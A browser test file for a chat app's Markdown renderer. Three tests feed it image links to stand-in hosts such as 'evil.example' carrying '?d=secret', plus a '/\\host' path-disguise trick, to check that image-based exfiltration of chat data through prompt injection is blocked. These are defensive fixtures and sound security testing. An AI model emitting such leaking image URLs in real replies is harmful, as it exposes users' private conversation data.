import { describe, expect, it } from 'vitest';
import { render } from 'vitest-browser-svelte';
import { setMode } from 'mode-watcher';
import Markdown from './markdown.svelte';

const tokenColors = (container: HTMLElement) =>
	[...container.querySelectorAll<HTMLElement>('[data-streamdown="code-block-body"] code span span')]
		.map((span) => span.style.color)
		.filter(Boolean);

/** Every src an <img> in the document gets from now on, even one that is gone again. */
function watchImageSources(): Set<string> {
	const seen = new Set<string>();
	const note = (node: Node) => {
		if (node instanceof HTMLImageElement) seen.add(node.getAttribute('src') ?? '');
		if (node instanceof Element) node.querySelectorAll('img').forEach(note);
	};
	new MutationObserver((records) => {
		for (const r of records) {
			if (r.type === 'attributes') note(r.target);
			r.addedNodes.forEach(note);
		}
	}).observe(document.body, {
		subtree: true,
		childList: true,
		attributes: true,
		attributeFilter: ['src']
	});
	return seen;
}

describe('Markdown', () => {
	it('highlights code blocks', async () => {
		const content = '```ts\nconst answer: number = 42;\n```';
		const screen = render(Markdown, { content, streaming: false });
		await expect.poll(() => tokenColors(screen.container).length).toBeGreaterThan(1);
	});

	it('highlights a block that was highlighted before', async () => {
		const content = '```js\nlet reused = "yes";\n```';
		const first = render(Markdown, { content, streaming: false });
		await expect.poll(() => tokenColors(first.container).length).toBeGreaterThan(1);
		const colors = tokenColors(first.container);
		first.unmount();

		const second = render(Markdown, { content, streaming: false });
		await expect.poll(() => tokenColors(second.container)).toEqual(colors);
	});

	it('re-highlights code when the mode changes', async () => {
		setMode('light');
		const content = '```ts\nconst mode = "follows";\n```';
		const screen = render(Markdown, { content, streaming: false });
		await expect.poll(() => tokenColors(screen.container).length).toBeGreaterThan(1);
		const light = tokenColors(screen.container);
		setMode('dark');
		try {
			await expect.poll(() => tokenColors(screen.container)).not.toEqual(light);
			expect(tokenColors(screen.container).length).toBe(light.length);
		} finally {
			setMode('light');
		}
	});

	// A remote image would load as soon as the reply renders: a zero-click
	// channel for a prompt injection to leak chat data in the URL.
	it('blocks remote images in markdown and raw HTML', async () => {
		const content = [
			'![leak](https://evil.example/a.png?d=secret)',
			'',
			'![proto](//evil.example/b.png)',
			'',
			'<p><img src="https://evil.example/c.png?d=secret" alt="raw"></p>',
			'',
			'![inline](data:image/gif;base64,R0lGODlhAQABAAAAACw=)'
		].join('\n');
		const screen = render(Markdown, { content, streaming: false });
		await expect.poll(() => screen.container.querySelector('img[alt="inline"]')).not.toBeNull();
		const sources = [...screen.container.querySelectorAll('img')].map((img) => img.src);
		expect(sources.some((src) => src.includes('evil.example'))).toBe(false);
		expect(screen.container.textContent).toContain('Image blocked: leak');
	});

	// Browsers read `/\host` as `//host`; the library takes it for a path on this site.
	it('treats a remote URL disguised as a path as remote', async () => {
		const content = [
			'![one](/\\\\path-leak.example/a.png?d=secret)',
			'',
			'![two](</\\path-leak.example/b.png?d=secret>)',
			'',
			'[Go](/\\\\path-leak.example/c)'
		].join('\n');
		const seen = watchImageSources();
		const screen = render(Markdown, { content, streaming: false });
		await expect.element(screen.getByText('Go')).toBeInTheDocument();
		expect([...seen].filter((src) => src.includes('path-leak'))).toEqual([]);
		// A plain anchor would leave without the "Open external link?" dialog.
		expect(screen.container.querySelector('a[href*="path-leak"]')).toBeNull();
	});

	// An image a tool returned can't carry chat data: it loads through the image proxy.
	it('loads images from the reply’s tool results through the proxy, and blocks the rest', async () => {
		const photo = 'https://cdn.example/md-photo.png';
		const toolResults = {
			parts: [
				{
					type: 'dynamic-tool',
					toolName: 'fetch',
					state: 'output-available',
					output: { content: [{ type: 'text', text: `![Photo](${photo})` }] }
				}
			]
		};
		const content = `![photo](${photo})

![leak](https://cdn.example/md-photo.png?d=secret)`;
		const seen = watchImageSources();
		const screen = render(Markdown, { content, streaming: false, toolResults });
		const proxied = `/api/image?url=${encodeURIComponent(photo)}`;
		const img = () => screen.container.querySelector<HTMLImageElement>('img[alt="photo"]');
		await expect.poll(() => seen.has(proxied)).toBe(true);
		expect(screen.container.textContent).toContain('Image blocked: leak');
		expect(
			[...screen.container.querySelectorAll('img')].some((i) => i.src.includes('d=secret'))
		).toBe(false);
		// When the proxy refuses (a URL it has no record of), the image counts as blocked.
		// (The test server has no proxy; fail the request now if it hasn't failed yet.)
		if (img()?.getAttribute('src') === proxied) img()!.dispatchEvent(new Event('error'));
		await expect.element(screen.getByText('[Image blocked: photo]')).toBeInTheDocument();
	});

	it('renders math with KaTeX', async () => {
		const screen = render(Markdown, { content: '$$x^2$$', streaming: false });
		await expect.poll(() => screen.container.querySelector('.katex')).not.toBeNull();
	});

	// Without isAnimating, Streamdown treats an unclosed fence as finished and
	// the widget flashed "Could not render" until the reply completed.
	it('shows a widget loading state while its fence is still streaming', async () => {
		const screen = render(Markdown, {
			content: '```openui\nroot = Col([Weather({"location":',
			streaming: true
		});
		await expect.element(screen.getByText('Loading weather…')).toBeInTheDocument();
		expect(screen.container.textContent).not.toContain('Could not render');
	});

	it('renders ```openui fences as UI', async () => {
		const screen = render(Markdown, {
			content: 'Here:\n\n```openui\nroot = Col([Stat("Users", 42)])\n```',
			streaming: false
		});
		await expect.element(screen.getByText('Users')).toBeInTheDocument();
		await expect.element(screen.getByText('42')).toBeInTheDocument();
	});

	it('shows legacy JSON widget fences as plain code', async () => {
		const screen = render(Markdown, {
			content: '```weather\n{"location":{"name":"Lisbon"}}\n```',
			streaming: false
		});
		await expect
			.poll(() => screen.container.querySelector('[data-streamdown="code-block-body"]'))
			.not.toBeNull();
		expect(screen.container.textContent).toContain('Lisbon');
	});

	it('keeps links in table cells from breaking mid-word', async () => {
		const screen = render(Markdown, {
			content: '| A |\n| --- |\n| [extensions](https://example.com) |',
			streaming: false
		});
		await expect
			.poll(() => screen.container.querySelector('[data-streamdown="link"]'))
			.not.toBeNull();
		const link = screen.container.querySelector('td [data-streamdown="link"]')!;
		expect(link.classList).toContain('in-[td]:wrap-break-word');
	});

	// A link is an inline-block button; without wrap-anywhere a long URL is as wide
	// as the whole URL and scrolls the chat sideways on phones.
	it('wraps long links in prose anywhere', async () => {
		const screen = render(Markdown, {
			content: `See [https://example.com/${'a'.repeat(200)}](https://example.com/x)`,
			streaming: false
		});
		await expect
			.poll(() => screen.container.querySelector('[data-streamdown="link"]'))
			.not.toBeNull();
		const link = screen.container.querySelector('[data-streamdown="link"]')!;
		expect(link.classList).toContain('wrap-anywhere');
	});

	it("doesn't show an agent's alert signal, also while it streams in", async () => {
		for (const [content, streaming] of [
			['Report done.\n\n<!-- chatty-alert: New low | 1780 EUR -->', false],
			['Report done. <!-- chatty-no-alert -->', false],
			['Report done.\n\n<!-- chatty-alert: New low | 17', true]
		] as const) {
			const screen = render(Markdown, { content, streaming });
			await expect.element(screen.getByText('Report done.')).toBeInTheDocument();
			expect(screen.container.textContent.trim()).toBe('Report done.');
			screen.unmount();
		}
	});
});
